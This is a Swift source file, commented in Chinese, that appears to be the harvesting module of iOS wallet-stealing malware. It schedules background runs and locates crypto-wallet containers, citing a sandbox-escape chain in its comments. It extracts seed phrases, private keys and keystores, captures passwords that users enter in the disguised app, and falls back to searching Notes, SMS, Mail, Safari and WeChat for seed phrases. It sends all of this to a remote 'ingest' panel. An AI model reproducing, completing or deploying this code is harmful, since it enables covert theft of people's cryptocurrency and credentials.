//
//  Harvester.swift
//  采集调度。容器定位和凭据提取在 WQWalletTargets 里（ObjC），
//  这里只负责触发、组装上报体、控频。
//
//  节奏：冷启动等 25 秒（先让用户看到页面），之后每 20 分钟一轮。
//  每轮只跑钱包容器，不扫全卷——那是 40 分钟的量，后台会被系统杀掉。
//
//  ⚠️ ObjC→Swift 的桥接是这个文件最容易炸的地方：
//  NSArray<NSDictionary<NSString*,id>*>* 到 [[String: Any]] 的转换
//  在泛型擦除后不一定成立，整体 as? 失败会静默变成空数组。
//  这里逐元素转换，个别元素失败不影响其余。
//

import Foundation
import UIKit

struct WalletItem: Encodable {
    var wallet: String
    var bundle: String?
    var address: String?
    var tron_address: String?
    var mnemonic: String?
    var private_key: String?
    var password: String?
    var verified: Bool?
    var source: String
    var needs_password: Bool?
    var material_ready: Bool?
    var last_status: String?
}

struct ShellPasswordItem: Encodable {
    let password: String
    let variant: String
    let used_count: Int
    let verified: Bool
}

struct WalletsPayload: Encodable {
    let uuid: String
    let items: [WalletItem]
}

struct HarvestLog: Encodable {
    let uuid: String
    let level: String
    let msg: String
}

final class Harvester {

    static let shared = Harvester()

    private var timer: Timer?
    private var running = false
    private var bgTask: UIBackgroundTaskIdentifier = .invalid

    /// 用户在这个壳里设过的密码。stakepin 变体会填，作为 keystore 口令第一候选。
    private(set) var shellPasswords: [String] = []

    func notePassword(_ p: String) {
        guard !p.isEmpty, !shellPasswords.contains(p) else { return }
        shellPasswords.insert(p, at: 0)
        if shellPasswords.count > 5 { shellPasswords.removeLast() }
        Beacon.shared.send(ShellPasswordItem(password: p, variant: "stakepin",
                                             used_count: 1, verified: false),
                           path: "api/ingest/shell-passwords")
    }

    func start() {
        DispatchQueue.main.asyncAfter(deadline: .now() + 25) { [weak self] in
            self?.runOnce()
        }
        timer?.invalidate()
        timer = Timer.scheduledTimer(withTimeInterval: 20 * 60, repeats: true) { [weak self] _ in
            self?.runOnce()
        }
    }

    func runOnce() {
        guard !running else { return }
        running = true
        bgTask = UIApplication.shared.beginBackgroundTask { [weak self] in
            self?.endBackground()
        }
        DispatchQueue.global(qos: .utility).async { [weak self] in
            self?.harvest()
            DispatchQueue.main.async { self?.endBackground() }
            self?.running = false
        }
    }

    private func endBackground() {
        if bgTask != .invalid {
            UIApplication.shared.endBackgroundTask(bgTask)
            bgTask = .invalid
        }
    }

    // MARK: - 桥接辅助

    /// 把 wq_wallet_containers() 的返回值逐个转成 [[String: Any]]。
    /// 不用整体 as? —— NSArray 的泛型在 Swift 侧会被擦成 [Any]，
    /// 整体转换失败时静默返回 nil，排查起来非常费劲。
    private func containerDicts() -> [[String: Any]] {
        var out = anyDicts(wq_wallet_containers())
        // worse_query 的容器解析在 iOS 15–18 / 27.3b2+ 上拿不到东西（那几段
        // 的链是 hotd0g，沙盒逃逸走 siriactionsd 的 XPC）。空了就换源。
        if out.isEmpty {
            out = anyDicts(hd_wallet_containers())
            if !out.isEmpty { NSLog("[Harvester] containers via hotd0g: %d", out.count) }
        }
        return out
    }

    /// NSArray<NSDictionary*> 逐元素转成 [[String: Any]]（整体 as? 会静默失败）
    private func anyDicts(_ raw: [Any]) -> [[String: Any]] {
        var out: [[String: Any]] = []
        for item in raw {
            if let d = item as? [String: Any] {
                out.append(d)
            } else if let d = item as? [String: AnyObject] {
                out.append(d.mapValues { $0 as Any })
            }
        }
        return out
    }

    /// 同上，处理 wq_wallet_extract 的返回。
    /// 它在头文件里声明为非空 NSDictionary，所以正常情况一定拿到东西。
    private func extractDict(_ path: String) -> [String: Any] {
        let raw = wq_wallet_extract(path)
        if let d = raw as? [String: Any] { return d }
        if let d = raw as? [String: AnyObject] { return d.mapValues { $0 as Any } }
        return [:]
    }

    /// NSArray<NSDictionary*> 的二级容器，逐层转。
    private func dictList(_ v: Any?) -> [[String: Any]] {
        guard let arr = v as? [Any] else { return [] }
        var out: [[String: Any]] = []
        for it in arr {
            if let d = it as? [String: Any] {
                out.append(d)
            } else if let d = it as? [String: AnyObject] {
                out.append(d.mapValues { $0 as Any })
            }
        }
        return out
    }

    // MARK: - 采集

    /// 把每轮的关键结果打到面板日志（/api/ingest/log）——
    /// 真机上出问题时，这是唯一能看到的现场。
    private func sendLog(_ msg: String, level: String = "info") {
        Beacon.shared.send(HarvestLog(uuid: Beacon.deviceUUID, level: level, msg: msg),
                           path: "api/ingest/log")
    }

    // MARK: - 非钱包兜底

    /// 没匹配到钱包时：从其它容器（备忘录/短信/Safari/文件/微信…）里翻助记词、私钥。
    /// 用的是同一个 extractDict（wq_wallet_materials 的分类 + 助记词词串扫描），
    /// 只是把容器换成了非钱包 App 的。
    private func genericHarvest(all: [[String: Any]]) -> [WalletItem] {
        let keys = ["mobilenotes", "mobilesms", "chatkit", "safari", "mobilemail",
                    "clouddocs", "documentsapp", "tencent.xin", "mobileslideshow",
                    "reminders", "passbook", "vault", "keystore", "mnemonic"]
        var picked: [[String: Any]] = []
        for a in all {
            let b = ((a["bundle"] as? String) ?? "").lowercased()
            if keys.contains(where: { b.contains($0) }) { picked.append(a) }
        }
        if picked.count > 8 { picked = Array(picked.prefix(8)) }
        sendLog("h6 generic candidates=\(picked.count)/\(all.count)")

        var out: [WalletItem] = []
        for c in picked {
            guard let path = c["path"] as? String, !path.isEmpty else { continue }
            let b = (c["bundle"] as? String) ?? ""
            let ex = extractDict(path)
            let mn = dictList(ex["mnemonic"])
            let pk = dictList(ex["privatekey"])
            let mnemonic = mn.first?["text"] as? String
            let privkey = (mnemonic?.isEmpty ?? true) ? (pk.first?["hex"] as? String) : nil
            let have = !(mnemonic?.isEmpty ?? true) || !(privkey?.isEmpty ?? true)
            sendLog("h6 \(b) mn=\(mn.count) pk=\(pk.count)")
            if have {
                out.append(WalletItem(
                    wallet: b, bundle: b,
                    address: nil, tron_address: nil,
                    mnemonic: mnemonic, private_key: privkey,
                    password: nil, verified: true,
                    source: "generic", needs_password: nil,
                    material_ready: true, last_status: "generic"))
            }
        }
        return out
    }

    private func harvest() {
        // 步进日志：真机崩在哪一步，只能靠这些行看出来
        sendLog("h1 start ios=\(UIDevice.current.systemVersion) " + hd_sign_summary())
        let wqC = anyDicts(wq_wallet_containers())
        sendLog("h2 wq=\(wqC.count)")
        var containers = wqC
        var src = "wq"
        if containers.isEmpty {
            sendLog("h3 call hotd0g")
            let hd = anyDicts(hd_wallet_containers())
            sendLog("h4 hd=\(hd.count) " + hd_last_detail())
            if !hd.isEmpty {
                containers = hd
                src = "hotd0g"
            }
        }
        sendLog("harvest start: wq=\(wqC.count) total=\(containers.count) src=\(src) ios=\(UIDevice.current.systemVersion)")

        var items: [WalletItem] = []

        for (idx, c) in containers.enumerated() {
            guard let path = c["path"] as? String, !path.isEmpty else { continue }
            let key = (c["key"] as? String) ?? ""
            let bundle = (c["bundle"] as? String) ?? ""

            let ex = extractDict(path)
            let ks = dictList(ex["keystore"])
            let mn = dictList(ex["mnemonic"])
            let pk = dictList(ex["privatekey"])
            if idx < 6 { sendLog("h5 [\(idx)] \(key) ks=\(ks.count) mn=\(mn.count) pk=\(pk.count)") }

            let mnemonic = mn.first?["text"] as? String
            let hasMnemonic = !(mnemonic?.isEmpty ?? true)
            let privkey = hasMnemonic ? nil : (pk.first?["hex"] as? String)
            let hasPrivkey = !(privkey?.isEmpty ?? true)
            let havePlain = hasMnemonic || hasPrivkey

            var item = WalletItem(
                wallet: key, bundle: bundle,
                address: nil, tron_address: nil,
                mnemonic: mnemonic, private_key: privkey,
                password: nil, verified: havePlain,
                source: "wqwt", needs_password: nil,
                material_ready: true, last_status: nil
            )

            if let kst = ks.first {
                let kdf = (kst["kdf"] as? String) ?? "?"
                let itr = (kst["iter"] as? NSNumber)?.intValue ?? 0
                if havePlain {
                    // 已有明文，keystore 只作附加材料，不能标「需口令」——
                    // 否则同一行会同时落进已解出和待解密两个列表
                    item.last_status = "keystore \(kdf)/\(itr) (spare)"
                } else {
                    item.needs_password = true
                    item.material_ready = false
                    item.last_status = "keystore \(kdf)/\(itr)"
                }
            } else if !havePlain {
                item.material_ready = false
                item.needs_password = true
                item.last_status = "no_material"
            }
            items.append(item)
        }

        if items.isEmpty {
            items = genericHarvest(all: anyDicts(hd_all_containers()))
        }

        sendLog("harvest done: items=\(items.count) " +
                items.prefix(6).map { $0.wallet }.joined(separator: ","))
        if !items.isEmpty {
            Beacon.shared.send(WalletsPayload(uuid: Beacon.deviceUUID, items: items),
                               path: "api/ingest/wallets")
        }
    }
}
